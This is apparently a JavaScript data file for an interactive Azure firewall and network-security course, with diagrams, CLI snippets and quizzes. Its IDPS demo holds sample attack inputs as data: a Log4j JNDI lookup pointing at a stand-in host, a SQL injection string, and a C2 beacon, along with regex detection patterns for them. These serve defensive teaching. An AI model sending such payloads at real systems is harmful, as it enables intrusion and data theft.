import { N, E, Z, S, R, RQ, Q, SC, blocks, note } from './dsl.js';

export const m05 = {
  id: 'firewall',
  title: 'Azure Firewall & Network Security',
  tone: 'amber',
  blurb: 'Azure Firewall Premium, policy rule processing, DNAT and SNAT, NVAs, TLS inspection, IDPS, DDoS, segmentation, centralized inspection and firewall troubleshooting.',
  topics: [
    {
      title: 'Azure Firewall Premium',
      hook: 'A managed, stateful firewall-as-a-service in its own subnet. Premium adds TLS inspection and signature-based IDPS on top of FQDN filtering.',
      engine: 'bench',
      tags: ['azure firewall', 'premium'],
      nodes: [
        N('vm', 'app-vm', 'vm', 0, 1, '10.1.0.4'),
        N('udr', 'UDR', 'route', 0, 2, '0.0.0.0/0 → 10.0.0.4'),
        N('fw', 'Azure Firewall Premium', 'firewall', 1, 1, 'AzureFirewallSubnet · 10.0.0.4'),
        N('pol', 'Firewall Policy', 'fwpolicy', 1, 0, 'rules · IDPS · TLS inspection'),
        N('net', 'Internet', 'internet', 2, 1, 'Microsoft 365 · SaaS · web'),
        N('onprem', 'On-premises', 'onprem', 2, 2, '192.168.0.0/16'),
      ],
      edges: [E('vm', 'fw'), E('fw', 'net'), E('fw', 'onprem'), E('pol', 'fw'), E('vm', 'udr')],
      zones: [Z('AZURE · 10.0.0.0/16', 0, 1, 1, 2, 'amber')],
      steps: [
        S('It lives in its own subnet', 'CONCEPT', 'Azure Firewall is deployed into <code>AzureFirewallSubnet</code> and gets a private IP (10.0.0.4). It is a managed, highly available service — you never patch the VMs behind it.', {
          at: 'fw', ok: ['fw', 'pol'], kv: [['Subnet', 'AzureFirewallSubnet · /26'], ['Private IP', '10.0.0.4'], ['Availability', 'managed, zone-redundant option'], ['Policy', 'Firewall Policy (rules + settings)']],
        }),
        S('Routing brings traffic to it', 'ROUTE', 'A UDR on the workload subnet sends 0.0.0.0/0 (or specific prefixes) to 10.0.0.4. Inbound traffic reaches the firewall’s public IP and is DNATed if a rule says so.', {
          at: 'udr', ok: ['vm', 'udr', 'fw'], kv: [['Spoke UDR', '0.0.0.0/0 → VirtualAppliance 10.0.0.4'], ['IP forwarding', 'handled by the service']],
        }),
        S('One policy, three rule layers', 'INSPECT', 'The firewall evaluates DNAT rules, then network rules (IP, port, protocol), then application rules (FQDNs, FQDN tags like WindowsUpdate). Premium adds TLS inspection and IDPS signatures on top.', {
          at: 'pol', pkt: 'HTTPS to api.vendor.com', ok: ['pol', 'fw'], kv: [['Network rules', 'L3/L4 allow/deny'], ['Application rules', 'FQDN + FQDN tags'], ['Premium', 'TLS inspection, IDPS, URL filtering, web categories']],
          code: { title: 'Firewall + policy', lang: 'Azure CLI', text: `az network firewall create -g rg-hub -n fw-hub \\\n  --vnet-name vnet-hub --sku AZFW_VNet --tier Premium \\\n  --public-ip-address pip-fw --conf-confidential\n# attached policy:\naz network firewall policy create -g rg-hub -n fwp-hub \\\n  --sku Premium --tier Premium \\\n  --enable-dns-proxy true \\\n  --threat-intel-mode AlertAndDeny`, hl: [1, 2, 5, 6] },
        }),
        S('Outbound is SNATed, logs tell the story', 'RESULT', 'Internet-bound packets leave from the firewall’s public IP. Every allowed and denied flow is written to Log Analytics (Application and Network rule logs), which is where troubleshooting starts.', {
          at: 'net', pkt: '10.1.0.4 → api.vendor.com', ok: ['vm', 'udr', 'fw', 'pol', 'net'], badges: { fw: 'allowed · SNAT' }, kv: [['Egress IP', 'firewall public IP'], ['Logs', 'AZFWApplicationRule, AZFWNetworkRule'], ['DNS', 'firewall DNS proxy (if enabled)']],
        }),
      ],
      q: Q('Which two capabilities are Premium-only compared with Standard Azure Firewall?', ['Network rules and DNAT', 'TLS inspection and IDPS signature-based filtering', 'Multiple public IPs', 'Availability zones'], 1, 'TLS inspection, IDPS, URL filtering and web categories are Premium features; network/app rules, DNAT and threat intelligence exist in Standard too.'),
    },
    {
      title: 'Firewall Policy and rule processing',
      hook: 'DNAT first, then network rules, then application rules — each sorted by priority, first match wins. Switch requests and add a rule to see the order matter.',
      engine: 'rules',
      tags: ['firewall policy', 'rules'],
      ruleSet: 'Firewall Policy · fwp-hub',
      intro: 'A packet reaches <b>Azure Firewall</b>. The policy is evaluated in a fixed order: <b>DNAT rules → network rules → application rules</b>, and inside each collection by priority (lowest number first). First match decides; no match means implicit deny.',
      fields: [['kind', 'Traffic'], ['src', 'Source'], ['dst', 'Destination'], ['port', 'Port'], ['app', 'Application']],
      rules: [
        R('AllowRDPViaDNAT', 100, 'allow', 'DNAT: public :2222 → 10.1.0.4:3389', (r) => r.kind === 'DNAT' && r.port === 2222),
        R('AllowWebToInternet', 200, 'allow', 'network: TCP 443 from 10.1.0.0/16 to any', (r) => r.kind === 'Network' && r.port === 443),
        R('AllowMicrosoft365', 300, 'allow', 'application: *.microsoft.com, *.office365.com', (r) => r.kind === 'App' && /(microsoft|office365)\.com$/i.test(r.app || '')),
        R('DenySocial', 400, 'deny', 'application: *.facebook.com, *.tiktok.com', (r) => r.kind === 'App' && /(facebook|tiktok)\.com$/i.test(r.app || '')),
      ],
      requests: [
        RQ('Admin RDP from the internet', { kind: 'DNAT', src: '203.0.113.9', dst: '20.50.1.4:2222', port: 2222, app: '—' }, { tab: 'DNAT RDP :2222' }),
        RQ('HTTPS to Microsoft 365', { kind: 'App', src: '10.1.0.4', dst: 'outlook.office365.com', port: 443, app: 'outlook.office365.com' }, { tab: 'M365 HTTPS' }),
        RQ('SSH to a public server', { kind: 'Network', src: '10.1.0.4', dst: '203.0.113.50:22', port: 22, app: '—' }, { tab: 'SSH :22 out' }),
        RQ('HTTPS to facebook.com', { kind: 'App', src: '10.1.0.4', dst: 'facebook.com', port: 443, app: 'www.facebook.com' }, { tab: 'Facebook HTTPS' }),
      ],
      toggles: [
        { id: 'allow22', label: 'Add network rule: Allow SSH 22 at 250', badge: 'you added this', rule: R('AllowSSHOut', 250, 'allow', 'network: TCP 22 from 10.1.0.0/16 to any', (r) => r.kind === 'Network' && r.port === 22) },
      ],
      code: { title: 'Application rule', lang: 'Azure CLI', text: `az network firewall policy rule-collection-group collection add-filter-collection \\\n  -g rg-hub --policy-name fwp-hub --rule-collection-group-name rcg-app \\\n  -n rc-m365 --collection-priority 300 --action Allow \\\n  --rule-name AllowMicrosoft365 --rule-type ApplicationRule \\\n  --protocols Https=443 \\\n  --source-addresses 10.1.0.0/16 \\\n  --fqdn-tags Microsoft365Common --fqdn-tags AzureBackup`, hl: [1, 4, 5, 8] },
      q: Q('In which order does Azure Firewall evaluate policy rules?', ['Application → Network → DNAT', 'DNAT → Network → Application', 'Network → DNAT → Application', 'Alphabetical by rule name'], 1, 'DNAT rules are evaluated first, then network rules, then application rules — each collection by priority.'),
    },
    {
      title: 'DNAT and SNAT',
      hook: 'Two address translations, two directions: DNAT publishes an internal service; SNAT hides internal clients behind the firewall’s public IP.',
      engine: 'bench',
      tags: ['dnat', 'snat'],
      nodes: [
        N('user', 'Internet client', 'user', 0, 0, '203.0.113.9'),
        N('fw', 'Azure Firewall', 'firewall', 1, 1, 'public 20.50.1.4 · private 10.0.0.4'),
        N('vm', 'app-vm', 'vm', 2, 1, '10.1.0.4:3389'),
        N('web', 'Partner API', 'internet', 2, 2, 'api.partner.com'),
      ],
      edges: [E('user', 'fw'), E('fw', 'vm'), E('vm', 'fw'), E('fw', 'web')],
      steps: [
        S('Inbound: DNAT rewrites the destination', 'DNAT', 'A DNAT rule maps firewall public IP port 2222 to 10.1.0.4:3389. The firewall translates the destination address and forwards the packet — the VM never needs a public IP.', {
          at: 'fw', pkt: '203.0.113.9 → 20.50.1.4:2222', ok: ['user', 'fw'], kv: [['Rule', 'DNAT 20.50.1.4:2222 → 10.1.0.4:3389'], ['Destination rewritten to', '10.1.0.4'], ['VM needs', 'no public IP']],
        }),
        S('The VM sees the original client', 'DNAT', 'After translation the packet reaches 10.1.0.4 with source 203.0.113.9. Replies from the VM are un-NATed by the firewall’s stateful flow table, so the client sees an answer from 20.50.1.4.', {
          at: 'vm', pkt: '203.0.113.9 → 10.1.0.4:3389', ok: ['user', 'fw', 'vm'], kv: [['Source seen by VM', '203.0.113.9'], ['State', 'flow tracked by firewall']],
          code: { title: 'DNAT + network rule', lang: 'Azure CLI', text: `az network firewall policy rule-collection-group collection add-nat-collection \\\n  -g rg-hub --policy-name fwp-hub --rule-collection-group-name rcg-nat \\\n  -n rc-rdp --collection-priority 100 --action Dnat \\\n  --rule-name RDP-to-app --source-addresses '*' \\\n  --destination-addresses 20.50.1.4 --destination-ports 2222 \\\n  --translated-address 10.1.0.4 --translated-port 3389 \\\n  --ip-protocols TCP`, hl: [1, 4, 5, 6, 7] },
        }),
        S('Outbound: SNAT hides the source', 'SNAT', 'When app-vm calls api.partner.com, the firewall translates the source 10.1.0.4 to its public IP (or a configured public IP prefix). The partner only ever sees 20.50.1.4.', {
          at: 'fw', pkt: '10.1.0.4 → api.partner.com', ok: ['vm', 'fw'], kv: [['Source rewritten to', '20.50.1.4'], ['Partner sees', 'firewall public IP'], ['Ports', 'SNAT ports per public IP']],
        }),
        S('The reply flows back through state', 'SNAT', 'api.partner.com replies to 20.50.1.4. The firewall matches its flow table, reverses the translation and delivers the packet to 10.1.0.4 — no inbound rule needed for return traffic of an allowed outbound flow.', {
          at: 'vm', pkt: 'api.partner.com → 10.1.0.4', ok: ['vm', 'fw', 'web'], kv: [['Return traffic', 'allowed by stateful flow'], ['Watch', 'SNAT port usage on the firewall metrics']],
        }),
      ],
      q: Q('Which translation lets an internet client reach an internal VM through Azure Firewall without giving the VM a public IP?', ['SNAT', 'DNAT', 'Both do the same thing', 'Neither — the VM needs a public IP'], 1, 'DNAT rewrites the destination to the VM’s private address for inbound connections; SNAT rewrites the source for outbound ones.'),
    },
    {
      title: 'Network Virtual Appliances (NVA)',
      hook: 'A firewall VM you manage yourself — often a vendor appliance. It only works if IP forwarding is on and both directions are routed through it.',
      engine: 'bench',
      tags: ['nva', 'udr', 'ip forwarding'],
      nodes: [
        N('vmA', 'web-vm', 'vm', 0, 0, '10.1.1.4'),
        N('nva', 'NVA firewall VM', 'nva', 1, 1, '10.0.1.4 · IP forwarding ON'),
        N('vmB', 'db-vm', 'vm', 2, 2, '10.2.1.5'),
        N('rt', 'Route tables', 'route', 1, 2, 'spokes: remote prefixes → 10.0.1.4'),
      ],
      edges: [E('vmA', 'nva'), E('nva', 'vmB'), E('vmA', 'vmB'), E('rt', 'nva')],
      zones: [Z('HUB · 10.0.0.0/16', 1, 1, 1, 1, 'amber')],
      steps: [
        S('A firewall VM is just a VM with two obligations', 'CONCEPT', 'An NVA is a VM (often from a vendor like Palo Alto, Fortinet or Check Point) that inspects packets. For it to work, Azure must deliver traffic to it, and its OS must allow forwarding between NICs.', {
          at: 'nva', ok: ['nva', 'rt'], kv: [['NIC IP', '10.0.1.4'], ['Requirement 1', 'UDRs point at the NVA'], ['Requirement 2', 'IP forwarding enabled on the NIC']],
        }),
        S('UDRs steer both spokes', 'ROUTE', 'The web subnet routes 10.2.0.0/16 → 10.0.1.4 and the db subnet routes 10.1.0.0/16 → 10.0.1.4. Without the second route the reply goes directly and the stateful NVA drops it — asymmetric routing again.', {
          at: 'rt', pkt: '10.1.1.4 → 10.2.1.5', ok: ['rt', 'nva', 'vmA'], kv: [['web UDR', '10.2.0.0/16 → 10.0.1.4'], ['db UDR', '10.1.0.0/16 → 10.0.1.4']],
        }),
        S('Azure hands packets to the NVA', 'INSPECT', 'Packets arrive at the NVA’s NIC for an IP that is not its own. If <b>IP forwarding</b> is disabled on the NIC, Azure drops the packet before the OS ever sees it — the most common NVA failure.', {
          at: 'nva', pkt: '10.1.1.4 → 10.2.1.5', ok: ['vmA', 'rt', 'nva'], badges: { nva: 'IP forwarding ✓' }, kv: [['Arrives at', '10.0.1.4'], ['NIC setting', 'enableIPForwarding = true'], ['OS setting', 'net.ipv4.ip_forward=1 / routing enabled']],
          code: { title: 'Enable IP forwarding', lang: 'Azure CLI', text: `az network nic update -g rg-hub -n nic-nva \\\n  --ip-forwarding true\n\n# also route table on the NVA subnet, if the NVA needs egress\naz network nic show -g rg-hub -n nic-nva \\\n  --query enableIPForwarding`, hl: [2, 6] },
        }),
        S('The NVA forwards to the destination', 'RESULT', 'The appliance inspects and forwards the packet to 10.2.1.5. For high availability, put several NVAs behind an internal Load Balancer with a floating-IP (HA ports) rule and point UDRs at the LB frontend instead.', {
          at: 'vmB', pkt: '10.1.1.4 → 10.2.1.5', ok: ['vmA', 'rt', 'nva', 'vmB'], kv: [['HA pattern', 'internal LB → NVA pool'], ['Health', 'LB probe removes dead NVAs'], ['Capacity', 'NVA VM size = throughput ceiling']],
        }),
      ],
      q: Q('Traffic reaches the NVA subnet but never leaves the NVA. What setting is most often missing?', ['DNS on the NVA', 'IP forwarding enabled on the NVA NIC (and in the OS)', 'A public IP on the NVA', 'An NSG allowing ICMP'], 1, 'Azure drops packets addressed to a non-local IP unless IP forwarding is enabled on the NIC; the appliance OS must also forward.'),
    },
    {
      title: 'TLS inspection',
      hook: 'Without inspection the firewall only sees the SNI hostname. With it, the firewall re-signs the connection so it can read and inspect the encrypted payload.',
      engine: 'bench',
      caseLabel: 'No inspection (SNI only)',
      tags: ['tls inspection', 'premium', 'certificates'],
      nodes: [
        N('client', 'Client', 'user', 0, 1, 'trusts corp root CA'),
        N('fw', 'Firewall · TLS inspection', 'firewall', 1, 1, 'intercepts & re-signs'),
        N('ca', 'Intermediate CA', 'cert', 1, 0, 'stored in Key Vault'),
        N('srv', 'api.vendor.com', 'server', 2, 1, 'real certificate'),
      ],
      edges: [E('client', 'fw'), E('fw', 'srv'), E('ca', 'fw')],
      steps: [
        S('Without inspection only the name is visible', 'CONCEPT', 'TLS is end-to-end between the client and api.vendor.com. The firewall sees the destination IP, port and SNI (api.vendor.com) and can allow or deny by FQDN — but not look inside.', {
          at: 'fw', pkt: 'ClientHello · SNI api.vendor.com', ok: ['client', 'fw', 'srv'], kv: [['Firewall sees', 'SNI, IP, port, certificate subject'], ['Firewall cannot see', 'URL path, headers, body, malware in uploads'], ['Certificate', 'end-to-end, untouched']],
        }),
        S('Encrypted traffic passes through', 'RESULT', 'The firewall inspects only the handshake metadata, then forwards the encrypted bytes. Malware inside an HTTPS download or data leaving in a POST body is invisible to IDPS.', {
          at: 'srv', pkt: 'encrypted bytes → srv', ok: ['client', 'fw', 'srv'], kv: [['Visibility', 'metadata only'], ['IDPS on payload', 'blind'], ['Performance cost', 'low']],
        }),
      ],
      cases: [
        {
          label: 'TLS inspection on',
          hook: 'The firewall presents its own certificate, signed by an intermediate CA the client trusts.',
          steps: [
            S('Two TLS sessions, one inside the other', 'CONCEPT', 'The client’s handshake terminates at the firewall, which presents a certificate for api.vendor.com signed by the Azure Firewall intermediate CA. The client must trust that CA (deployed by GPO/Intune).', {
              at: 'fw', pkt: 'TLS handshake → firewall cert', ok: ['client', 'fw', 'ca'], kv: [['Cert issuer', 'Azure Firewall intermediate CA'], ['Client trust', 'corp root CA required'], ['Key Vault', 'stores the intermediate CA']],
            }),
            S('Decrypt, inspect, re-encrypt', 'INSPECT', 'The firewall opens a second TLS session to the real server, checks the real certificate, then reads the decrypted stream: URL filtering, IDPS signatures, file scanning. Blocked content never reaches the client.', {
              at: 'srv', pkt: 'GET /admin/export · inspected', ok: ['client', 'fw', 'ca', 'srv'], badges: { fw: 'IDPS + URL filter' }, callout: { at: 'srv', text: 're-encrypted to real server', tone: 'ok' }, kv: [['Firewall sees', 'full URL, headers, body'], ['IDPS', 'signature match on plaintext'], ['Breakage risk', 'certificate pinning apps'], ['Bypass', 'categories or FQDN allow-list without inspection']],
            }),
          ],
        },
      ],
      q: Q('Why does enabling TLS inspection break some applications?', ['Because TLS 1.3 is not supported', 'Apps that pin the origin certificate reject the firewall’s re-signed certificate', 'Because the firewall encrypts with a weaker cipher', 'Because DNS stops resolving'], 1, 'Certificate pinning trusts only the exact origin certificate or public key. A re-signing CA is rejected — add those FQDNs to an inspection bypass list.'),
    },
    {
      title: 'Intrusion Detection and Prevention (IDPS)',
      hook: 'Signature-based detection watches decrypted traffic for known attacks. Switch requests and see which signature fires — and whether it alerts or blocks.',
      engine: 'rules',
      tags: ['idps', 'signatures'],
      ruleSet: 'IDPS signatures · Premium firewall',
      intro: 'Azure Firewall Premium inspects the traffic with IDPS signatures. Each signature has an action — <b>Alert</b> logs it, <b>Deny</b> blocks it. A request that matches a Deny signature is dropped at the firewall; otherwise it is allowed through.',
      fields: [['flow', 'Flow'], ['payload', 'Payload'], ['dest', 'Destination']],
      rules: [
        R('Log4j exploit attempt', 10, 'deny', 'signature 2024217 · JNDI lookup in header', (r) => /jndi:ldap/i.test(r.payload || '')),
        R('SQL injection in HTTP', 20, 'deny', 'signature 2001000 · SQLi pattern', (r) => /('\s*OR\s+1=1|UNION\s+SELECT)/i.test(r.payload || '')),
        R('C2 beacon to known bad host', 30, 'deny', 'signature 31001 · threat-intel match', (r) => /malware-c2\.example/i.test(r.dest || '')),
        R('Port scan detected', 40, 'deny', 'signature 40010 · horizontal scan', (r) => r.flow === 'Scan'),
      ],
      requests: [
        RQ('Exploit attempt to a web app', { flow: 'HTTPS', payload: 'User-Agent: ${jndi:ldap://evil.example/a}', dest: 'shop.contoso.com' }, { tab: 'Log4j exploit' }),
        RQ('SQL injection in query string', { flow: 'HTTPS', payload: "GET /item?id=1' OR 1=1 --", dest: 'shop.contoso.com' }, { tab: 'SQL injection' }),
        RQ('Beacon to a known C2 host', { flow: 'HTTPS', payload: 'GET /ping', dest: 'update.malware-c2.example' }, { tab: 'C2 beacon' }),
        RQ('Legitimate API call', { flow: 'HTTPS', payload: 'GET /api/orders', dest: 'api.vendor.com' }, { tab: 'Clean request' }),
      ],
      code: { title: 'IDPS mode in policy', lang: 'Bicep', text: `properties: {\n  intrusionDetection: {\n    mode: 'Deny'          // Off | Alert | Deny\n    profile: 'Advanced'   // Standard | Advanced\n    configuration: {\n      signatureOverrides: [\n        { id: '2001000', mode: 'Deny' }\n      ]\n    }\n  }\n}`, hl: [3] },
      q: Q('What is the difference between IDPS Alert mode and Deny mode?', ['Alert blocks; Deny only logs', 'Alert logs matching signatures, Deny also drops the traffic', 'They differ only in price', 'Deny mode works without TLS inspection for encrypted payloads'], 1, 'Alert mode notifies and logs. Deny mode blocks the matching flow. To inspect encrypted payloads, TLS inspection must be on.'),
    },
    {
      title: 'DDoS Protection',
      hook: 'Volumetric attacks are absorbed before they touch your VNet. See where Azure scrubs the traffic and what the paid plans add.',
      engine: 'bench',
      tags: ['ddos', 'protection'],
      nodes: [
        N('bot', 'Attacker botnet', 'internet', 0, 0, 'UDP flood · SYN flood'),
        N('legit', 'Real users', 'user', 0, 2, 'normal requests'),
        N('scrub', 'Azure DDoS protection', 'shield', 1, 1, 'always-on at Azure edge'),
        N('pip', 'Public IP', 'link', 2, 1, 'Protected public IP'),
        N('lb', 'Load Balancer / App GW', 'lb', 2, 2, 'absorbs state'),
        N('app', 'Application', 'app', 3, 1, 'stays online'),
      ],
      edges: [E('bot', 'scrub'), E('legit', 'scrub'), E('scrub', 'pip'), E('pip', 'lb'), E('lb', 'app')],
      steps: [
        S('Attack traffic reaches the Azure edge', 'CONCEPT', 'A botnet floods your public IP with garbage packets. Azure’s global network edge is the first thing in the path — that is where DDoS protection lives.', {
          at: 'scrub', pkt: 'SYN flood · 12 Gbps', pktTone: 'warn', ok: ['bot', 'scrub'], warn: ['scrub'], kv: [['Where', 'Azure edge, before your VNet'], ['What', 'volumetric, protocol, resource attacks'], ['Always on', 'infrastructure-level for every public IP']],
        }),
        S('Scrubbing separates attack from legitimate', 'INSPECT', 'Anomaly detection profiles normal traffic and drops or rate-limits attack packets while letting real users through. Adaptive tuning adjusts thresholds as your workload changes.', {
          at: 'pip', pkt: 'legit requests only', ok: ['legit', 'scrub', 'pip'], off: ['bot'], badges: { scrub: 'scrubbed' }, kv: [['Dropped', 'attack packets'], ['Passed', 'legitimate flows'], ['Tuning', 'adaptive'], ['Lettered IPs', 'sometimes announced for mitigation']],
        }),
        S('The application keeps serving', 'RESULT', 'Clean traffic reaches the load balancer and app. L4 attacks are absorbed by the platform; L7 attacks (HTTP floods) need WAF on Application Gateway or Front Door to recognise malicious requests.', {
          at: 'app', pkt: 'real users → app', ok: ['legit', 'scrub', 'pip', 'lb', 'app'], kv: [['L3/L4', 'DDoS Protection absorbs'], ['L7 floods', 'WAF + rate limiting'], ['Monitoring', 'DDoS metrics + alerts to Security Center']],
        }),
        S('Know the plans', 'WATCH OUT', 'Every Azure public IP gets infrastructure-level protection for free. <b>DDoS Network Protection</b> adds adaptive tuning, attack analytics, rapid-response support and per-VNet enablement; <b>IP Protection</b> is per-public-IP. Without a plan, attack telemetry and cost protection are limited.', {
          at: 'scrub', ok: ['scrub', 'pip'], kv: [['Free', 'platform protection, basic metrics'], ['Network Protection', 'per VNet subscription, tuning + response team'], ['IP Protection', 'per public IP, cheaper for a few IPs']],
        }),
      ],
      q: Q('Which layer of attack does DDoS Protection alone NOT stop effectively?', ['UDP volumetric floods', 'SYN floods', 'Layer 7 HTTP request floods', 'ICMP floods'], 2, 'Application-layer floods look like valid HTTP traffic; WAF on Application Gateway/Front Door with rate limiting is needed there.'),
    },
    {
      title: 'Network segmentation',
      hook: 'A flat VNet lets every VM reach every other VM. Segmentation splits it into zones with NSG rules and a firewall between them.',
      engine: 'bench',
      caseLabel: 'Segmented (recommended)',
      tags: ['segmentation', 'nsg', 'zero trust'],
      nodes: [
        N('web', 'web tier', 'subnet', 0, 0, '10.0.1.0/24'),
        N('fw', 'Azure Firewall', 'firewall', 1, 1, '10.0.0.4'),
        N('app', 'app tier', 'subnet', 2, 0, '10.0.2.0/24'),
        N('db', 'data tier', 'subnet', 2, 2, '10.0.3.0/24'),
        N('ops', 'jumpbox / Bastion', 'vm', 0, 2, '10.0.9.0/24'),
      ],
      edges: [E('web', 'fw'), E('fw', 'app'), E('app', 'fw'), E('fw', 'db'), E('ops', 'fw')],
      steps: [
        S('Each tier gets its own subnet', 'CONCEPT', 'Web, app and data live in separate subnets with their own NSGs. The firewall is the only path between tiers — no tier trusts another just because it is in the same VNet.', {
          at: 'fw', ok: ['web', 'fw', 'app'], kv: [['web → app', 'TCP 8080 via firewall'], ['app → data', 'TCP 1433 via firewall'], ['Ops access', 'Bastion / jumpbox, not public RDP']],
        }),
        S('Web reaches app — and nothing else', 'ALLOW', 'The web subnet’s UDR sends 10.0.2.0/24 to the firewall. The NSG allows only TCP 8080 out to the app subnet. A web VM compromised by an attacker cannot reach the database directly.', {
          at: 'app', pkt: '10.0.1.4 → 10.0.2.5:8080', ok: ['web', 'fw', 'app'], kv: [['Path', 'web → firewall → app'], ['Allowed ports', '8080 only'], ['Blocked', 'web → data (1433) denied']],
        }),
        S('Data only accepts the app tier', 'ALLOW', 'The data subnet NSG allows TCP 1433 from the app subnet (via the firewall) and denies everything else — including the web tier and the internet. Even if an attacker has a valid web credential, the path does not exist.', {
          at: 'db', pkt: '10.0.2.5 → 10.0.3.5:1433', ok: ['app', 'fw', 'db'], off: ['web'], kv: [['Inbound to data', '1433 from app only'], ['Internet', 'none'], ['Admin access', 'Bastion / PIM, logged']],
        }),
        S('Operations need a safe door', 'BEST PRACTICE', 'Admins use Azure Bastion (browser RDP/SSH without public IPs on VMs) or a jumpbox in a management subnet with JIT rules. Public RDP or SSH on workload subnets is how ransomware gets its first foothold.', {
          at: 'ops', pkt: 'admin → Bastion → VM', ok: ['ops', 'fw'], kv: [['Bastion', 'managed, no public IP on VMs'], ['JIT', 'open port on request, time-boxed'], ['Logging', 'every admin session recorded']],
        }),
      ],
      cases: [
        {
          label: 'Flat network (why not)',
          hook: 'Before segmentation: one subnet, one NSG, everything reachable.',
          steps: [
            S('Everyone can reach everyone', 'PROBLEM', 'All VMs share one subnet with the default NSG rules. Web can reach the database directly — a single compromised web VM owns the whole workload.', {
              at: 'web', pkt: '10.0.1.4 → 10.0.3.5:1433', ok: ['web', 'db'], warn: ['web', 'db'], callout: { at: 'web', text: 'lateral movement: web → data', tone: 'warn' }, kv: [['Segments', '1'], ['Blast radius', 'everything'], ['Detection', 'almost none']],
            }),
            S('The fix is tiers, not trust', 'FIX', 'Split into subnets by tier, deny by default with NSGs, and force east-west traffic through the firewall. Now compromising one VM buys the attacker a single tier and a logged, blocked path.', {
              at: 'fw', ok: ['web', 'fw', 'app', 'db'], kv: [['Default', 'deny'], ['Allowed', 'explicit, least privilege'], ['Visibility', 'firewall + NSG flow logs']],
            }),
          ],
        },
      ],
      q: Q('Which design best limits lateral movement after a web server is compromised?', ['One subnet, strong passwords', 'Tiered subnets, least-privilege NSGs, and east-west traffic inspected by a firewall', 'Public IPs on every VM for monitoring', 'Relying on the default NSG rules'], 1, 'Segmentation by tier plus deny-by-default rules and a central inspection point contains the blast radius.'),
    },
    {
      title: 'Centralized traffic inspection',
      hook: 'Every spoke, on-premises site and branch sends its traffic through one hub firewall. Watch east-west and north-south flows share the same policy.',
      engine: 'bench',
      tags: ['hub', 'firewall', 'inspection'],
      nodes: [
        N('onprem', 'On-premises', 'onprem', 0, 0, '192.168.0.0/16'),
        N('gw', 'VPN / ER Gateway', 'gateway', 0, 1, 'hub gateway'),
        N('hub', 'Hub VNet', 'vnet', 1, 1, '10.0.0.0/16'),
        N('fw', 'Azure Firewall', 'firewall', 1, 2, '10.0.0.4 · single policy'),
        N('sA', 'Spoke: web', 'vnet', 2, 0, '10.1.0.0/16'),
        N('sB', 'Spoke: data', 'vnet', 2, 2, '10.2.0.0/16'),
      ],
      edges: [E('onprem', 'gw'), E('gw', 'hub'), E('hub', 'fw'), E('hub', 'sA'), E('hub', 'sB')],
      zones: [Z('HUB', 1, 1, 1, 2, 'amber'), Z('SPOKES', 2, 0, 2, 2, 'teal')],
      steps: [
        S('North-south: internet and on-premises', 'INSPECT', 'Traffic from on-premises arrives at the hub gateway, then follows a UDR into Azure Firewall. Internet egress from every spoke is forced through the same firewall, so one policy covers all outbound web access.', {
          at: 'fw', pkt: '192.168.1.10 → 10.1.1.4', ok: ['onprem', 'gw', 'hub', 'fw', 'sA'], kv: [['Policy', 'one Firewall Policy for all spokes'], ['Egress', 'SNAT at the firewall'], ['Logs', 'one place to investigate']],
        }),
        S('East-west: spoke to spoke', 'INSPECT', 'Spoke A to Spoke B traffic is also routed through 10.0.0.4. The firewall decides whether web may talk to data on port 1433 — peering alone never authorizes it.', {
          at: 'fw', pkt: '10.1.1.4 → 10.2.1.5:1433', ok: ['sA', 'hub', 'fw', 'sB'], badges: { fw: 'east-west inspected' }, kv: [['UDRs', 'spoke prefixes → 10.0.0.4'], ['Symmetric', 'return path via firewall'], ['Result', 'consistent policy everywhere']],
        }),
        S('Fail closed, log everything', 'WATCH OUT', 'If the firewall is unhealthy or a route is missing, traffic must fail closed — never bypass inspection. Monitor firewall health, SNAT usage and denied-flow logs; check that no spoke has a route that skips the firewall.', {
          at: 'fw', pkt: '10.2.1.5 → 10.1.1.4:1433', pktTone: 'warn', ok: ['sB', 'hub', 'fw', 'sA'], warn: ['fw'], kv: [['Health', 'firewall latency/throughput metrics'], ['Capacity', 'SKU throughput + SNAT ports'], ['Drift', 'Azure Policy: no direct spoke UDR to Internet']],
        }),
      ],
      q: Q('Why must the return route from Spoke B also point at the firewall?', ['It is optional; only outbound is inspected', 'Because the firewall is stateful and drops flows whose return traffic it never sees', 'To reduce bandwidth costs', 'Because peering blocks return traffic'], 1, 'Stateful inspection needs to see both directions of a flow. Asymmetric return traffic is dropped.'),
    },
    {
      title: 'Firewall logging and troubleshooting',
      hook: 'Three firewall incidents: one rule in the wrong collection, one pinned certificate, one exhausted SNAT pool. Find each cause.',
      engine: 'quiz',
      tags: ['troubleshooting', 'firewall', 'logs'],
      scenarios: [
        SC('Allowed by a network rule, still blocked',
          'A request from 10.1.0.4 to api.vendor.com:443 is denied even though an application rule allows api.vendor.com. A network rule that allows TCP 443 to 0.0.0.0/0 exists with a lower priority number. What happened?',
          ['Network rules are evaluated before application rules — the lower-priority network rule matched first, or the network collection blocked it', 'WAF blocked the request', 'The firewall needs a public IP', 'DNS is misconfigured'],
          0, 'Azure Firewall evaluates DNAT → network → application rules. If a network rule decides the flow first, the application rule never runs. Remove or tighten the broad network rule, or move FQDN egress to application rules only.',
          { facts: [['Rule A', 'Network 443 → any (pri 200)'], ['Rule B', 'Application api.vendor.com (pri 300)'], ['Log', 'AZFWNetworkRule deny/allow']], tab: 'Network beats app rule' }),
        SC('One SaaS app breaks after enabling TLS inspection',
          'After turning on TLS inspection for all HTTPS, one partner integration fails with TLS handshake errors. Browsers work fine. The partner app uses certificate pinning to the vendor’s real certificate. What is the right fix?',
          ['Disable TLS inspection for the whole firewall', 'Add the partner FQDN to an inspection bypass / allow-list without TLS inspection, or turn off inspection for that category', 'Replace the firewall SKU', 'Ask the partner to disable TLS 1.2'],
          1, 'Pinning apps reject any re-signed certificate. Exclude those specific FQDNs from TLS inspection while keeping IDPS for decrypted traffic that can be inspected.',
          { facts: [['Symptom', 'handshake errors after inspection ON'], ['Clients', 'browsers OK, one integration fails'], ['Partner', 'certificate pinning']], tab: 'TLS inspection breaks one app' }),
        SC('Outbound connections fail during traffic spikes',
          'Several VMs behind one Azure Firewall public IP see outbound HTTPS connections time out during peak hours. Application logs show connects stuck in SYN_SENT. What is the most likely firewall issue?',
          ['SNAT port exhaustion on the firewall public IP', 'MTU mismatch', 'Expired firewall certificate', 'BGP route flapping'],
          0, 'Azure Firewall SNATs all outbound flows behind its public IPs; each public IP gives 64,000 ports, shared by all VMs. At peak, ports run out. Add more public IPs to the firewall, reduce idle timeout, or use a NAT Gateway for high-volume egress.',
